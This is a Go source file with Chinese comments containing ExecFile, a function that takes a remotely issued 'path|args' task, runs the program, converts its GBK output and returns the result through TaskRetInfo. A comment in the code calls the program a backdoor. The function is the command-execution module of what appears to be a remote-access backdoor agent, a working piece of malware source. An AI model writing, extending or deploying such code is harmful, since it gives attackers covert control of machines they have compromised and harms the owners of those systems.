package core

import (
	"golang.org/x/text/encoding/simplifiedchinese"
	"os/exec"
	"strings"
)

// 命令执行
func ExecFile(newkey string, task_type string, task_time int64, cmd string) {
	cmdlines := strings.SplitN(cmd, "|", 2)
	// 内容格式是「路径|参数」，缺分隔符说明任务畸形：
	// 直接取 cmdlines[1] 会越界 panic，把后门带走。
	if len(cmdlines) < 2 {
		TaskRetInfo(newkey, "执行程序任务参数错误：缺少参数分隔符", task_time)
		return
	}
	args := strings.Fields(cmdlines[1])
	rst := cmdlines[0] + "已执行"
	output, err_exec := exec.Command(cmdlines[0], args...).Output()
	output_utf8, err_gbktoutf8 := simplifiedchinese.GBK.NewDecoder().Bytes(output)
	if err_gbktoutf8 != nil {
		output_utf8 = []byte("命令执行成功但编码转换错误！")
	}
	if err_exec != nil {
		rst = "程序：" + cmdlines[0] + " 执行失败！报错：" + err_exec.Error()
	} else {
		rst = "执行成功!\n" + string(output_utf8)
	}
	TaskRetInfo(newkey, rst, task_time)
	return
}
